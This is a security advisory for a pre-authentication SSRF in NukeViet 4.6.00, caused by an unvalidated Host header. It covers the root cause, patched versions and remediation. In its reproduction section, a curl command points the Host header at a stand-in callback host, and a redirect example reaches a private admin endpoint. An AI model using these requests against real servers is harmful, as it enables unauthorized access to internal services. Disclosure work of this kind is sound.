---
id: "ghsa-8xch-674f-grqr"
title: "GHSA-8xch-674f-grqr: NukeViet: Pre-authentication SSRF via incomplete X-Forwarded-Host fix"
aliases:
  - "GHSA-8xch-674f-grqr"
  - "CVE-2026-94561"
order: 79738869
ghsa:
  id: "GHSA-8xch-674f-grqr"
  severity: "HIGH"
  published: "2026-11-30T20:30:45Z"
  modified: "2026-11-30T20:30:45Z"
  ecosystems:
    - "Packagist"
  packages:
    - "nukeviet/nukeviet"
  cwes:
    - "CWE-918"
---

# GHSA-8xch-674f-grqr: NukeViet: Pre-authentication SSRF via incomplete X-Forwarded-Host fix

| Field | Value |
| --- | --- |
| Advisory | GHSA-8xch-674f-grqr |
| Aliases | CVE-2026-94561 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N` |
| Weaknesses | [CWE-918](https://cwe.mitre.org/data/definitions/918.html) |
| Published | 2026-11-30T20:30:45Z |
| Modified | 2026-11-30T20:30:45Z |
| Reviewed by GitHub | 2026-11-30T20:30:45Z |
| Published by NVD | 2026-11-20T19:18:55Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Packagist | nukeviet/nukeviet | introduced 4.6.00, fixed 4.6.01 |  |

## Details

#### Summary

NukeViet 4.6.00 remains vulnerable to pre-authentication SSRF despite the fix for CVE-2026-55372 / GHSA-4chg-4752-w88r.

The fix validates the host derived from `X-Forwarded-Host`, but NukeViet separately retains the ordinary `Host` header as `NV_SERVER_NAME`. During server-information cache initialization, `set_ini_file()` constructs a cURL URL from this unvalidated value and sends the request before validating it.

An unauthenticated attacker can supply the legitimate configured domain in `X-Forwarded-Host` while placing an attacker-selected destination in `Host`.

#### Affected version

- NukeViet 4.6.00
- Commit: `f47de5cd6577d0d49449754be9bafe9081be4981`
- No authentication required

#### Root cause

- `Server.php` stores `Host` and `X-Forwarded-Host` separately.
- `mainfile.php` performs the early allowlist check only on the value derived from `X-Forwarded-Host`.
- `ini.php` uses the unvalidated ordinary host in an outbound cURL request and follows redirects.
- The ordinary host is rejected only after the outbound request has occurred.

#### Reproduction

Use a fresh callback host reachable from the NukeViet server:

```bash
curl --http1.1 -i http://TARGET/ \
  -H 'Host: FRESH_CALLBACK_HOST' \
  -H 'X-Forwarded-Host: LEGITIMATE_DOMAIN' \
  -H 'Connection: close'
```

No session cookie or credentials are required. A `400 Bad Request` response is expected because the SSRF occurs before the late host rejection.

The callback receives:

```http
POST /index.php HTTP/1.1
Host: FRESH_CALLBACK_HOST
Referer: http://LEGITIMATE_DOMAIN
Content-Type: application/x-www-form-urlencoded

__serverInfoUpdate=1
```

#### Verified impact

In a controlled test, the callback server returned:

```http
HTTP/1.1 302 Found
Location: http://PRIVATE_IP:8081/internal/admin/reload?source=ssrf-proof
```

NukeViet followed the redirect, and the private service received:

```http
GET /internal/admin/reload?source=ssrf-proof HTTP/1.1
Host: PRIVATE_IP:8081
```

This proves that an unauthenticated attacker can reach an attacker-selected private HTTP host, port, and path. This could invoke internal administrative endpoints that rely on private-network access as authentication.

The SSRF is blind: response bodies are not returned to the attacker. RCE and response-data theft were not demonstrated.

#### Remediation

- Validate the ordinary `Host` before loading `ini.php` or performing any side effect.
- Do not construct server-side request URLs from request headers; use a configured canonical origin.
- Disable redirect following for this internal request.
- Trust forwarded headers only from configured reverse proxies.

https://github.com/user-attachments/assets/963af555-34d9-4be5-8618-1c70651e20ba


[nukeviet_ssrf_poc.py](https://github.com/user-attachments/files/30169107/nukeviet_ssrf_poc.py)

## References

- WEB: <https://github.com/nukeviet/nukeviet/security/advisories/GHSA-8xch-674f-grqr>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-94561>
- WEB: <https://github.com/nukeviet/nukeviet/commit/a2ceabdacd5fb3135bde6cdfb106e76b24736095>
- WEB: <https://github.com/nukeviet/nukeviet/commit/b5305fe257a7487c7b8fbe74b31a9554793be720>
- PACKAGE: <https://github.com/nukeviet/nukeviet>
- WEB: <https://github.com/nukeviet/nukeviet/releases/tag/4.6.01>
- WEB: <https://nukeviet.vn/vi/news/Tin-tuc/thong-bao-phat-hanh-nukeviet-4-6-01-857.html>
